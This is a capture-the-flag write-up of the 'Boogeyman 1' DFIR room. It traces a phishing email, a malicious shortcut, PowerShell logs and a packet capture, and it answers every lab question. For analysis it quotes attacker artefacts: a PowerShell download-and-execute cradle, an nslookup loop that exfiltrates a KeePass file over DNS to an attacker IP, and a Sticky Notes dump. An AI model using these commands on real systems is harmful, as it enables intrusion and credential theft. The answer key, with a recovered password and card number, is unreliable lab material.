# Boogeyman 1 👹

A new threat actor emerges from the wild using the name Boogeyman. Are you afraid of the Boogeyman?

## Task 1: [Introduction] New threat in town.

### 1. Scenario & Objective

* **Room:** Boogeyman 1 (Premium DFIR / Threat Hunting Challenge Room ~120 min).
* **Goal:** Uncover the Tactics, Techniques, and Procedures (TTPs) executed by an emerging threat group (Boogeyman) from initial access through actions on objectives on a compromised workstation (Julianne's workstation).
* **Investigation Angle:** Unlike Tempest (Windows EVTX + Timeline Explorer), Boogeyman 1 puts you on an Ubuntu Linux forensic workstation, focusing heavily on phishing analysis (`dump.eml` + `.lnk`), JSON-formatted PowerShell logs (`powershell.json`), and packet captures (`capture.pcapng`).

### 2. Prerequisites

Recommended rooms before starting:

* Phishing Analysis Fundamentals
* Phishing Analysis Tools
* Windows Event Logs
* Wireshark: Traffic Analysis
* Tshark: The Basics

### 3. Lab Deployment & Artefacts

1. Click Start Lab Machine in the upper-right corner of the task.
2. Wait 3–5 minutes for services to initialize (use Show Split View if the VM pane is hidden).
3. Navigate to the artefacts directory:
```bash
cd /home/ubuntu/Desktop/artefacts
ls -la

```


4. **Provided Artefacts:**
* `dump.eml` Copy of the phishing email.
* `powershell.json` JSON-formatted PowerShell logs from Julianne's workstation (extracted from the original `.evtx` file using `evtx2json`).
* `capture.pcapng` Network packet capture from the same workstation.



### 4. Forensic Toolset Overview

* **GUI Tools:**
* Thunderbird = Open-source email client for inspecting `dump.eml` (headers, HTML body, attachments).
* Wireshark = GUI-based packet analyzer for inspecting `capture.pcapng` streams and objects.


* **CLI / Forensics Tools:**
* LNKParse3 = Python package for parsing binary Windows Shortcut (`.lnk`) files (extracts target paths, command-line arguments, working directories, timestamps, and metadata).
* Tshark = CLI version of Wireshark for fast packet filtering and extraction.
* `jq` = Lightweight command-line JSON processor for filtering and querying `powershell.json`.


* **Built-in Linux Text-Processing Utilities:**
* `grep` = Pattern searching across logs and text.
* `sed` = Stream editing / text transformation.
* `awk` = Column-based parsing and extraction.
* `base64` = Decoding obfuscated Base64 payloads on the fly.



### Real-World SOC / DFIR Tips & Extra Context

* Follow the chronological artefact pipeline:
1. Start with `dump.eml` (email headers, sender/spoofing checks, attachment) to identify the initial delivery mechanism.
2. Parse any `.lnk` attachment with LNKParse3 to uncover the exact execution command / downloader launched when Julianne clicked it.
3. Pivot to `powershell.json` with `jq` to reconstruct the post-exploitation PowerShell script blocks (Event ID 4104) and decode Base64 commands.
4. Correlate with `capture.pcapng` using `tshark` / Wireshark to verify DNS queries, HTTP downloads, C2 traffic, and data exfiltration.


* **Quick `jq` warm-up command once your VM is up:**
```bash
jq 'length' powershell.json
jq '.[0]' powershell.json

```


* **Quick anchor:**
> "In Boogeyman 1, I investigate a full attack chain starting from a phishing email on Julianne's workstation. Working from /home/ubuntu/Desktop/artefacts, I inspect dump.eml in Thunderbird, analyze any malicious shortcut attachments with LNKParse3, query the extracted PowerShell logs (powershell.json) using jq, and correlate the host execution against capture.pcapng using Wireshark and tshark to map the threat actor's TTPs."



## Task 2: [Email Analysis] Look at that headers!

### 1. Scenario & Threat Context

* **Target Organization:** Quick Logistics LLC (Finance department).
* **Lure / Pretext:** A follow-up email regarding an unpaid invoice purporting to come from business partner B Packaging Inc.
* **Threat Attribution:** Boogeyman, targeting logistics workflows via a malicious email attachment.
* **Primary Artefact:** `/home/ubuntu/Desktop/artefacts/dump.eml`

### 2. Two Investigation Workflows

1. **GUI Path (Fastest for headers + saving attachment):**
* Open `dump.eml` in Thunderbird (or inspect raw headers directly in a terminal/editor for full accuracy).
* Save the attachment, extract the archive (using the password noted in the email body/headers), and inspect the extracted file.


2. **CLI Path (Reproducible, audit-friendly):**
* Inspect headers and MIME boundaries (`grep -E '^(From|To|Subject|Return-Path|DKIM-Signature|List-Unsubscribe):' dump.eml`).
* Carve and decode the Base64 attachment block at the bottom of the MIME message:
```bash
cat <PAYLOAD_FILE> | base64 -d > Invoice.zip

```


* Extract the archive and parse the Windows shortcut with `lnkparse`:
```bash
lnkparse <LNK_FILE>

```





### Step-by-Step Guide to Answering Every Task 2 Question

1. **What is the email address used to send the phishing email?**
* Check the `From:` header in `dump.eml`
* **Answer:** agriffin@bpakcaging.xyz

<img width="1226" height="964" alt="from email sender" src="https://github.com/user-attachments/assets/79003c6b-ba51-41c5-9b5b-e9a868743a61" />

---

2. **What is the email address of the victim?**
* Check the `To:` header in `dump.eml`
* From previous question Q1 in the screenshoot you can see the victims email!
* **Answer:** julianne.westcott@hotmail.com

---

3. **What is the name of the third-party mail relay service used by the attacker based on the DKIM-Signature and List-Unsubscribe headers?**
* Inspect the `d=` / `i=` signing domains inside `DKIM-Signature` and the domain inside `List-Unsubscribe` (for example, marketing/transactional ESPs such as Mailchimp, SendGrid, Mailgun, etc.).
* Open source and filter `ctrl + F` and type `DKIM` and you will find the answer!
* **Answer:** elasticemail

<img width="1199" height="884" alt="elastic third part " src="https://github.com/user-attachments/assets/b362eb2c-8e69-4afc-98ac-5cdc7247f49d" />

---

4. **What is the name of the file inside the encrypted attachment?**
* List the archive contents (`unzip -l <archive.zip>` or `7z l <archive.zip>`) before or after unlocking it typically a deceptive `.lnk` file disguised as an invoice/document.
* Download the zip file and save it on Desktop open the terminal and type:
```bash
unzip -l Invoice.zip

```


* **Answer:** Invoice_20230103.lnk

<img width="1204" height="884" alt="name of unzip file " src="https://github.com/user-attachments/assets/fdc96e44-8432-4596-9114-c4f7577f27cc" />

---

5. **What is the password of the encrypted attachment?**
* Read the email body (and/or HTML part) of `dump.eml` phishing lures with password-protected ZIPs almost always hand the password directly to the victim to bypass mail-gateway scanning.
* **Answer:** Invoice2023!

<img width="1159" height="823" alt="password " src="https://github.com/user-attachments/assets/c8900783-be08-4d9b-b749-a8b9d0dacd99" />

---

6. **Based on the result of the lnkparse tool, what is the encoded payload found in the Command Line Arguments field?**
* Run `lnkparse <LNK_FILE>` and locate the Command Line Arguments field. Copy the encoded string (commonly Base64 passed to `powershell.exe -enc` / `-EncodedCommand` or similar).
* You can use Message Header Analyzer to see more organized the file more easy to find the encode copy all the source of email in Thunderbird and Paste in Message Header Analyzer
* **Answer:** aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==

<img width="1227" height="906" alt="encoded data " src="https://github.com/user-attachments/assets/c71dfc26-4f33-45fb-93ec-05b614c000c1" />

---

### Real-World SOC / DFIR Tips & Extra Context

* Why `DKIM-Signature` + `List-Unsubscribe` matter in phishing triage: Legitimate B2B invoice disputes rarely traverse bulk newsletter/ESP relays. A mismatch between the displayed From brand (B Packaging Inc.) and a third-party `DKIM-Signature` domain is a strong BEC / spoofing / relay-abuse signal though always check SPF/DKIM/DMARC alignment rather than relying on one header alone.
* Verify archive integrity before decoding/extracting: Hash `dump.eml` and the carved attachment (`sha256sum`) first, and avoid executing `.lnk` targets inspect only the metadata and argument strings.
* Watch for line endings when carving Base64 manually: Raw `.eml` MIME parts often use CRLF (`\r\n`) line endings and blank lines before the boundary; strip `\r` (`tr -d '\r'`) or verify `file Invoice.zip` right after `base64 -d`.
* **Quick anchor:**
> "In Task 2, I triage dump.eml by validating From, To, DKIM-Signature, and List-Unsubscribe headers to identify the sender, victim, and any third-party mail relay. After carving or exporting the password-protected attachment and noting the lure password from the email body, I inspect the extracted shortcut with lnkparse to recover the encoded command-line payload for decoding."



### Extra plus:

This Base64 string is UTF-16LE (the classic PowerShell `-EncodedCommand` format evidenced by the empty/null characters between each letter in the decoded text).

1. **Decoded Payload**
`iex (new-object net.webclient).downloadstring('[http://files.bpackaging.xyz/update](http://files.bpackaging.xyz/update)')`
What it does:
* `iex` (`Invoke-Expression`) immediately executes the downloaded code in memory.
* `New-Object Net.WebClient` makes an HTTP request and retrieves the text/script from `[http://files.bpackaging.xyz/update](http://files.bpackaging.xyz/update)`.
* `-nop -windowstyle hidden` hides the console window and skips loading the profile.


2. **How to decode it on Linux / in a VM (CLI)**
```bash
echo "aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==" | base64 -d | iconv -f UTF-16LE -t UTF-8

```


(If `iconv` isn't handy, you can also use `python3`:)
```bash
python3 -c "import base64; print(base64.b64decode('AaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==').decode('utf-16le'))"

```


3. **How to decode it in CyberChef**
* Paste the Base64 string into Input.
* Add From Base64 (leave `A-Za-z0-9+/=` as is).
* Add Decode text and select UTF-16LE (1200).

<img width="1908" height="680" alt="decoded base64 and decode in cybercf" src="https://github.com/user-attachments/assets/dec7440b-7f04-4de6-84f8-535132542a56" />

---

## Task 3: [Endpoint Security] Are you sure that’s an invoice?

### 1. What Is Happening in This Stage?

In Task 2, you extracted the malicious `.lnk` shortcut from the encrypted attachment and recovered the encoded PowerShell payload. Now, in Task 3, you pivot into `powershell.json` (PowerShell Script Block / Operational logs exported via `evtx2json`) to reconstruct everything the attacker executed on Julianne's workstation:

* Initial staging & Command and Control (C2) setup
* Internal enumeration & downloading secondary tooling (`sq3.exe` SQLite3 CLI)
* Accessing application databases/credentials
* Locating a sensitive `.kdbx` file (KeePass password database)
* Encoding & exfiltrating that sensitive file out of the network

### 2. Essential `jq` Workflow for `powershell.json`

Before answering the questions, inspect the schema of a single event and sort chronologically:

```bash
# 1. Inspect the first record to learn the exact field names (e.g., Timestamp, Message, EventID, Payload)
jq '.' powershell.json | head -n 40

# 2. Sort all events chronologically by Timestamp (if wrapped in an array or newline-delimited JSON)
cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[]'

# 3. Extract Timestamp + key script/command text (adjust field names to match step 1)
cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | {Timestamp, Message}'

# 4. Search directly for suspicious keywords inside the JSON logs
grep -iE "http|sq3|kdbx|base64|exfil|curl|iwr|Invoke-WebRequest" powershell.json

```

### Step-by-Step Guide to Answering Every Task 3 Question

#### Question 1:

**What are the domains used by the attacker for file hosting and C2? Provide the domains in alphabetical order. (e.g. a.domain.com,b.domain.com)**

* **Answer:** cdn.bpakcaging.xyz,files.bpakcaging.xyz
* Where to look: You can find answer in two ways:
* First one: open the file with double click `powershell.json` in artefacts folder and you can go in search tool.

<img width="1208" height="823" alt="search tool" src="https://github.com/user-attachments/assets/14f38677-0bb2-4d66-adc4-53859f33f8e3" />

---

* Search for `bpakcaging` and go up and down with keys and you will find the domains!!!

<img width="1199" height="859" alt="bpakcing files in pulma " src="https://github.com/user-attachments/assets/f7593a65-7f23-498d-a286-f523e760fbfe" />

---

* Another one with the filter in terminal:
```bash
jq -r '
.. | strings
| scan("(?i)(?:a-z0-9?\\.)+(?:[a-z]{2,})")
' powershell.json | sort -u

```

* `.. | strings` = recursively traverses all fields in the JSON and extracts only the text values.
* `scan(...)` = a regex that searches for anything following a "something.something" format (domains, but it also captures `.exe`, `.ps`, `.sqlite`, `.kdbx`, etc.).
* `sort -u` = sorts the results and removes duplicates.

* What to extract: You will find two distinct domains one used to host/download tools and one used as the C2 server.
* Format tip: Sort them alphabetically, comma-delimited with no spaces (`domain1.com,domain2.com`).

<img width="1223" height="844" alt="another way to domain terminal" src="https://github.com/user-attachments/assets/14cad86b-8890-4ce5-8c9f-02fb0392a626" />

---

#### Question 2:

**What is the name of the enumeration tool downloaded by the attacker?**

* Where to look: From previous question you can see after Invoke Web Request Command
* What to look for: Common Windows enumeration scripts/binaries (such as Seatbelt, winPEAS, SharpHound, BloodHound, PowerView, etc.) downloaded right after initial access.
* In this case Seatbelt
* **Answer:** Seatbelt

<img width="1223" height="844" alt="seatbelt" src="https://github.com/user-attachments/assets/add28cc3-70db-4b07-8405-58d889372b21" />

---

#### Question 3:

**What is the file accessed by the attacker using the downloaded `sq3.exe` binary? Provide the full file path with escaped backslashes.**

* Where to look: Run
```bash
cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | .ScriptBlockText // empty' | sort -u | grep -iE "sq3\.exe|plum\.sqlite|cd “

```


* You will see this:
* `jq -s -c 'sort_by(.Timestamp) | .[]'` = collects all JSON records (`-s`), sorts them chronologically by `Timestamp`, and outputs them one by one (`-c`).
* `jq '{ScriptBlockText}'` = extracts only the `ScriptBlockText` field (which contains the executed PowerShell code).
* `sort -u` = removes duplicates.
* `grep -e "sq3.exe" -e "cd"` = filters for lines containing `sq3.exe` or `cd` (since an attacker often executes `cd` to enter the database directory before opening it with `sq3.exe`).


* How the path is reconstructed from the `cd` lines:
* `cd C:\\` → `C:\`
* `cd Users` → `C:\Users\`
* `cd j.westcott` → `C:\Users\j.westcott\`
* `cd Public` / `cd Music` / `cd ..` (this represents navigation to `C:\Users\j.westcott\Music`, where `sq3.exe` was downloaded)
* Then, the following is executed: `.\Music\sq3.exe AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`


* Why `j.westcott` instead of Julianne: Although the task scenario mentions Julianne, the user folder in the actual workstation logs is `j.westcott`. Therefore, in DFIR, one should always verify the actual `pwd` / `whoami` artifact from the logs, rather than relying solely on the ticket description.
* What `sq3.exe` is: Attackers commonly rename `sqlite3.exe` to `sq3.exe` to query local SQLite databases (such as browser history/credentials, Slack, Outlook/Thunderbird, or local app DBs) straight from the command line without installing anything.
* Format tip: Copy the exact full file path passed to `sq3.exe` and keep escaped backslashes (`\\`), exactly as shown in the JSON log (for example: `C:\\Users\\Julianne\\AppData\\...`).
* **Answer:** `C:\\Users\\j.westcott\\AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite`

<img width="1229" height="622" alt="full path sq3 lite" src="https://github.com/user-attachments/assets/06a676b5-6103-4880-a115-098fa116ed04" />

---

#### Question 4:

**What is the software that uses the file in Q3?**

* How to answer: Look at the directory path and filename from Q3 (`AppData\Local\...`). The application name is usually right in the path
* **Answer:** MicrosoftStickyNotes

---

#### Question 5:

**What is the name of the exfiltrated file?**
* Type this command in terminal :
* `cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | .ScriptBlockText // empty' | sort -u | grep -iE "kdbx|base64|tobase64|certutil|curl|invoke-restmethod|invoke-webrequest|cdn\.bpakcaging”`
* Where to look: Search `powershell.json` for `.kdbx`
* What to extract: Copy only the filename (including the `.kdbx` extension).
* **Answer:** protected_data.kdbx

<img width="1228" height="490" alt="protected data kdx" src="https://github.com/user-attachments/assets/56c29a3d-173a-41ba-aef5-d131b16e7437" />

---

* Or in another way go in folder artefacts double click `powershell.json` and search with ctrl + K  `kdbx`

---

#### Question 6:

**What type of file uses the `.kdbx` file extension?**

* Concept: A `.kdbx` file is a KeePass Password Database (an encrypted vault created by KeePass / KeePassXC to store usernames, passwords, URLs, and notes).
* Common accepted answer: KeePass Password Database (or password database match the room's exact phrasing if prompted).
* **Answer:** KeePass

#### Question 7:

**What is the encoding used during the exfiltration attempt of the sensitive file?**

* Where to look: Inspect the PowerShell commands immediately around the `.kdbx` file path. Look for calls such as `[Convert]::ToBase64String`, `certutil -encode`, hex conversion (`-f $_`), or GZip compression before transmission.
* Common indicator: Most PowerShell exfiltration scripts convert binary files like `.kdbx` into base64 (or hex) so they can be sent safely inside HTTP requests or DNS queries.
* **Answer:** hex

<img width="1220" height="925" alt="hex" src="https://github.com/user-attachments/assets/f7b6030f-4311-4c2a-851c-37c3156d91c2" />

---

#### Question 8:

**What is the tool used for exfiltration?**

* Where to look: From the previous question in the screenshot you will see
* **Answer:** nslookup

<img width="1206" height="889" alt="nslookup" src="https://github.com/user-attachments/assets/b5155b9f-2274-41b7-8ca5-3ead42241aa3" />

---

* "`nslookup` is a CLI DNS query tool used to resolve domains and inspect records. In `powershell.json`, the attacker abuses it for DNS exfiltration splitting the hex-encoded `protected_data.kdbx` into subdomains (`$line.bpakcaging.xyz`) sent to `167.71.211.113` so data rides over DNS traffic."
```text
$hex -split '(\\S{50})'; ForEach ($line in $split) { nslookup -q=A \"$line.bpakcaging.xyz\" $destination;} echo \"Done\";;pwd"

```


* In short: it splits the hex-encoded file into 50-character chunks and sends them out as DNS requests (A records) to the attacker's server (DNS exfiltration).
* `$hex -split '(\S{50})'` = splits the `$hex` string into 50-character segments (excluding whitespace).
* `ForEach ($line in $split) { nslookup -q=A "$line.bpakcaging.xyz" $destination; }` = for each segment, it sends a DNS A query for `<50_hex_characters>.bpakcaging.xyz` directly to `$destination` (`167.71.211.113`).
* `echo "Done";;pwd` = prints "Done" upon completion and displays the current directory.



### Real-World SOC / DFIR Tips & Extra Context

* Why attackers target `.kdbx` files: Stealing a single KeePass database is a jackpot for threat actors even though it is encrypted, attackers take it offline and brute-force the master password with Hashcat (`-m 13400` for KeePass) using wordlists and rules.
* Why `sqlite3.exe` (`sq3.exe`) is a classic Living-off-the-Land / stealth tactic: Many browsers and desktop apps store bookmarks, cookies, history, and saved metadata in local SQLite databases. Querying them via a renamed `sqlite3.exe` binary lets attackers extract intelligence quietly from the CLI without triggering GUI alerts or dumping memory.
* Notice JSON escaping in forensic logs: When EVTX logs are converted to JSON (`evtx2json`), Windows path backslashes (`\`) are automatically escaped as double backslashes (`\\`). Always check whether a TryHackMe question asks for raw (`\`) or JSON-escaped (`\\`) paths here, Q3 explicitly asks for escaped backslashes (`\\`).
* **Quick anchor:**
> "In Task 3, I parse powershell.json with jq sorted by Timestamp to reconstruct the attacker's post-exploitation sequence. I isolate the file-hosting and C2 domains, identify the enumeration tool and the local database queried by the renamed SQLite binary (sq3.exe), and trace the discovery, encoding, and exfiltration of the KeePass password database (.kdbx) along with the utility used to transmit it."
>

---

## Task 4: [Network Traffic Analysis] They got us. Call the bank immediately!

### 1. What Is Happening in This Stage?

In Task 3, you reconstructed the attacker's host-side activity from `powershell.json` identifying the staging/C2 infrastructure (`files.bpakcaging.xyz`, `cdn.bpakcaging.xyz:8080`), the SQLite enumeration of `plum.sqlite`, and the hex-encoded DNS exfiltration of `protected_data.kdbx` toward `167.71.211.113`. In Task 4, you pivot to `capture.pcapng` (using Wireshark and/or `tshark`) to:

* Fingerprint the web server / HTTP software hosting the payload/file server.
* Confirm the HTTP method used by the C2 channel to return command outputs.
* Verify the network protocol carrying the exfiltration traffic.
* Reassemble and decode the exfiltrated `protected_data.kdbx` archive to recover its password and the credit card number stored inside.

### 2. Anchors Carried Over from Task 3

* File-hosting / staging domain: `files.bpakcaging.xyz`
* C2 server: `cdn.bpakcaging.xyz:8080`
* Exfiltrated vault: `protected_data.kdbx`
* Encoding scheme: Hexadecimal (`ToString X2`)
* Exfiltration mechanism: `nslookup -q=A` sending 50-character hex chunks as subdomains under `bpakcaging.xyz` to `167.71.211.113`

### Step-by-Step Guide to Answering Every Task 4 Question

#### Question 1:

**What software is used by the attacker to host its presumed file/payload server?**

* Where to look: Filter `capture.pcapng` for HTTP traffic involving `files.bpakcaging.xyz` (or its resolved IP).
* Wireshark workflow:
1. Filter: `http.host contains "bpakcaging"` (or `ip.addr == <staging_IP> && http`).
2. Right-click a response packet → Follow → HTTP Stream.
3. Inspect the `Server:` response header (e.g., Werkzeug, Python/BaseHTTP, Apache, nginx, Go net/http, etc.).


* **tshark quick check:**
```bash
tshark -r capture.pcapng -Y 'http.host contains "bpakcaging"' -T fields -e ip.src -e http.request.uri -e http.response.code
tshark -r capture.pcapng -Y 'http.server' -T fields -e ip.src -e http.server | sort -u

```


* **Answer:** Python
* Wireshark:

<img width="1223" height="912" alt="python wireshark" src="https://github.com/user-attachments/assets/3ef8a968-da6a-4265-aba2-e1d50f9fbc4d" />

---

* Tshark:

<img width="987" height="650" alt="tshark server" src="https://github.com/user-attachments/assets/98cd9f3b-33fa-44e9-9d40-5adaa7baee9b" />

---

#### Question 2:

**What HTTP method is used by the C2 for the output of the commands executed by the attacker?**

* Where to look: Inspect the C2 traffic to `cdn.bpakcaging.xyz` on port 8080 (remembering from Task 3's `ScriptBlockText` that the PowerShell loop polls with `Invoke-WebRequest` and posts execution results back).
* **Wireshark / tshark check:**
```bash
tshark -r capture.pcapng -Y 'tcp.port == 8080 && http.request' -T fields -e http.request.method -e http.request.uri | sort -u

```


* What to verify: Compare the polling request against the result-submission request command output uploads typically use `POST` (with the encoded output in the body).
* **Answer:** POST

<img width="987" height="250" alt="croped tshark post " src="https://github.com/user-attachments/assets/efc31733-1059-4bf6-930c-ae64624163a1" />

---

#### Question 3:

**What is the protocol used during the exfiltration activity?**

* Where to look: Filter `capture.pcapng` around the `167.71.211.113` / `bpakcaging.xyz` exfiltration bursts seen in Task 3.
* **Wireshark / tshark check:**
```bash
tshark -r capture.pcapng -Y 'ip.addr == 167.71.211.113' -T fields -e frame.protocols | sort -u

```


* Expected answer: DNS (specifically DNS A queries carrying hex-encoded subdomain chunks).
* **Answer:** dns

<img width="1011" height="199" alt="dns" src="https://github.com/user-attachments/assets/b5bc7ee7-cc27-4458-bcfc-5d44bc384048" />

---

DNS translates human-readable domain names into IP addresses and carries routing/verification records, typically over UDP/TCP port 53. In incident response, defenders watch it closely because attackers abuse DNS for C2 and tunneling encoding data into subdomains to slip past perimeter controls.

#### Question 4:

**What is the password of the exfiltrated file?**

##### Finding the Password of the Exfiltrated KeePass File (`protected_data.kdbx`)

* **Objective:** Recover the master password for the exfiltrated `protected_data.kdbx` database from the captured C2 network traffic (`capture.pcapng`) by decoding HTTP POST exfiltration payloads sent to port 8080.
* **Step 1: Extract Raw HTTP POST Payloads from the C2 Channel**
The attacker used port 8080 to send command outputs back to the C2 server via HTTP POST requests. Extract the `http.file_data` field from those packets:
```bash
tshark -r capture.pcapng -Y 'tcp.port == 8080 && http.request.method == "POST"' -T fields -e http.file_data

```


* What this does: Reads `capture.pcapng`, filters strictly for HTTP POST traffic on TCP port 8080, and prints the request body.
* Observation: The raw output appears as space-separated decimal ASCII codes (e.g., `46` = `.`, `68` = `D`, `101` = `e`) rather than readable text.


* **Step 2: Decode the Decimal ASCII Payloads into Readable Text**
Convert the decimal ASCII numbers into characters using Python:
```bash
tshark -r capture.pcapng -Y 'tcp.port == 8080 && http.request.method == "POST"' -T fields -e http.file_data \
  | python3 -c 'import sys; data = sys.stdin.read().split(); print("".join(chr(int(x)) for x in data if x.isdigit()))'

```


(Best practice for DFIR reporting: preserve the frame number for each payload and save the decoded output to a file so you can build an accurate timeline and reference the exact packet.)
```bash
tshark -r capture.pcapng -Y 'tcp.port == 8080 && http.request.method == "POST"' -T fields -e frame.number -e http.file_data \
  | while read -r frame nums; do
      echo "=== FRAME $frame ==="
      python3 -c "print(''.join(chr(int(x)) for x in '$nums'.split() if x.isdigit()))"
    done > post_decoded.txt

```


* What this does: Splits the input into individual decimal values, converts each valid integer with `chr(int(x))`, labels each block with its `frame.number`, and writes the result to `post_decoded.txt`.


* **Step 3: Search the Decoded Output for Password & Sticky Notes Artifacts**
Run a case-insensitive regex search for keywords related to KeePass, credentials, and Sticky Notes (`plum.sqlite`):
```bash
grep -iE "pass|kdbx|keepass|pin|card|secret|note|plum" post_decoded.txt

```


* Issue encountered: `grep` returned `Binary file post_decoded.txt matches` because the decoded HTTP bodies contained non-printable/control characters.
* **Fix 1 (force text mode with `-a`):**
```bash
grep -aiE "pass|kdbx|keepass|pin|card|secret|note|plum|password" post_decoded.txt

```


* **Fix 2 (extract only readable ASCII strings first):**
```bash
strings -n 4 post_decoded.txt | grep -iE "pass|kdbx|keepass|pin|card|secret|note|plum|password"

```


* Finding: The output revealed the `protected_data.kdbx` file, the Sticky Notes database (`plum.sqlite`) under `C:\Users\j.westcott\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState`, and a note entry referencing:
`\id=868150bd-a564-423b-9256-70d3781794b1 Master Password`


* **Step 4: Pull Surrounding Context to Reveal the Password**
Use `grep -aC 5` to print 5 lines of context before and after the note ID:
```bash
grep -aC 5 "868150bd-a564-423b-9256-70d3781794b1" post_decoded.txt

```


* **Result (FRAME 44467):**
```text
=== FRAME 44467 ===
\id=868150bd-a564-423b-9256-70d3781794b1 Master Password
\id=ad8b52f0-e1bb-40f6-bbf9-47a53f9180ab %p9^3!lL^Mz47E2GaT^y|ManagedPosition=...

```


* Recovered Password: `%p9^3!lL^Mz47E2GaT^y`

<img width="1268" height="444" alt="master pass tshark " src="https://github.com/user-attachments/assets/15c7db9e-687c-4415-b208-86e463f85599" />


* **Short Summary:**
> "To recover the password for protected_data.kdbx, I filtered capture.pcapng for HTTP POST C2 traffic on port 8080 using tshark. Because the http.file_data payloads were encoded as decimal ASCII values, I piped them through a Python one-liner to decode them into readable text while preserving frame numbers in post_decoded.txt. After forcing text-mode searching with grep -a and strings, I located a Sticky Notes (plum.sqlite) reference to Master Password under ID 868150bd-a564-423b-9256-70d3781794b1. Pulling 5 lines of context with grep -aC 5 surfaced Frame 44467, which contained the KeePass master password: %p9^3!lL^Mz47E2GaT^y."



#### Question 5:

**What is the credit card number stored inside the exfiltrated file?**

* In Terminal filter type this:
```bash
tshark -r capture.pcapng -Y "ip.dst==167.71.211.113 and dns" -T fields -e dns.qry.name \
  | grep -E '[A-F0-9]+\.bpakcaging\.xyz$' \
  | cut -d'.' -f1 \
  | tr -d '\n' \
  | xxd -p -r > protected_data.kdbx

```

<img width="744" height="370" alt="created kdbx again " src="https://github.com/user-attachments/assets/d02ea1e7-d09f-426e-b82d-2a069a318d1d" />

---

* Where to look: Once `protected_data.kdbx` is reconstructed and opened, inspect the database entries, notes, and attachments for payment card details and copy only the exact card number required by the prompt.
* **Answer:** 4024007128269551
* Go Inside the folder in artefacts:

<img width="693" height="402" alt="protected icon " src="https://github.com/user-attachments/assets/ef7c858f-62df-4636-9ee1-63d9d4ba8333" />

---

* Enter master password:

<img width="721" height="416" alt="enter master pass" src="https://github.com/user-attachments/assets/1280e9cc-e1d0-4892-8c25-35addc9a8dbb" />

---

* Account Number inside Advanced:

<img width="714" height="398" alt="account numer " src="https://github.com/user-attachments/assets/a2f14316-c9b5-4e90-8cbd-7bfe50bf9b49" />

---

### Real-World SOC / DFIR Tips & Extra Context

* **Deduplicate DNS exfiltration before hex-decoding:** Stub resolvers and `nslookup` retries often repeat the same A query. If you concatenate duplicate chunks without deduplicating and ordering by frame/timestamp, `bytes.fromhex()` will either fail or corrupt the `.kdbx` container.
* **Check `Server:` banners with healthy skepticism:** HTTP `Server` headers can be spoofed or reflect a reverse proxy/framework rather than the origin implant, so treat them as a strong triage lead alongside URI patterns and status codes.
* **Handle payment card data carefully in reports:** In real SOC/DFIR reporting (PCI-DSS awareness), redact PANs in screenshots, tickets, and public GitHub write-ups—only enter the exact value in the lab answer box if the room explicitly requires it.
* **Quick Macedonian anchor:** Во Task 4 од capture.pcapng ги потврдуваш HTTP Server софтверот, C2 методот за резултати (POST), ексфилтрацискиот протокол (DNS), и потоа ги составуваш hex-деловите во protected_data.kdbx за да ги извадиш лозинката и бројот на картичката.
* **Quick Summury:**
> "In Task 4, I correlate the Task 3 indicators against capture.pcapng using Wireshark and tshark to fingerprint the staging server's HTTP banner, verify the C2 method used for command output, and confirm DNS as the exfiltration transport. Reassembling the deduplicated hex subdomains reconstructs protected_data.kdbx, allowing me to verify the vault password and assess the exposed payment card impact."



### Extra for Question 4 finding master password in Wireshark:

**What is the password of the exfiltrated file?**

#### Finding the Password of `protected_data.kdbx` Using Wireshark & CyberChef

* **Objective:** Recover the master password for the exfiltrated KeePass database (`protected_data.kdbx`) by tracing the attacker's SQLite query against Windows Sticky Notes (`plum.sqlite`) inside `capture.pcapng` and decoding the C2 response with CyberChef.
* **Step 1: Filter HTTP Traffic for `sq3.exe`**
Open `capture.pcapng` in Wireshark and apply the following display filter to locate where the attacker used the renamed SQLite executable:
```text
http contains "sq3.exe"

```
<img width="784" height="373" alt="1" src="https://github.com/user-attachments/assets/0c1465c7-d276-4d41-9efb-41b621d16fbc" />

---

* What this shows: Four HTTP packets appear, including the download request (`GET /sq3.exe`) and the later C2 responses (`HTTP/1.0 200 OK`) notably Frame 44459 from `159.89.205.40` to `10.10.182.255`.


* **Step 2: Follow the HTTP Stream to Inspect the Attacker's Command**
Right-click Frame 44459 and select Follow → HTTP Stream (`tcp.stream eq 749`).
* What you see: The C2 server (`cdn.bpakcaging.xyz:8080`) sends the following command back to the victim's machine:
```text
.\Music\sq3.exe AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite "SELECT * from NOTE limit 100";pwd

```

<img width="687" height="361" alt="2" src="https://github.com/user-attachments/assets/9aaad9aa-b253-492b-81ca-bcf9bc327cad" />

---

* Why this matters: The attacker is dumping up to 100 entries from the victim's Windows Sticky Notes database (`plum.sqlite`) to search for stored credentials.


* **Step 3: Move to the Next TCP Stream (`tcp.stream eq 750`) & Locate the Output**
Because the C2 agent opens a new TCP conversation to return the command output, switch the display filter to:
```text
tcp.stream eq 750

```


Locate the HTTP POST packet (Frame 44467), then right-click → Follow → HTTP Stream (with Show and save data as: ASCII).
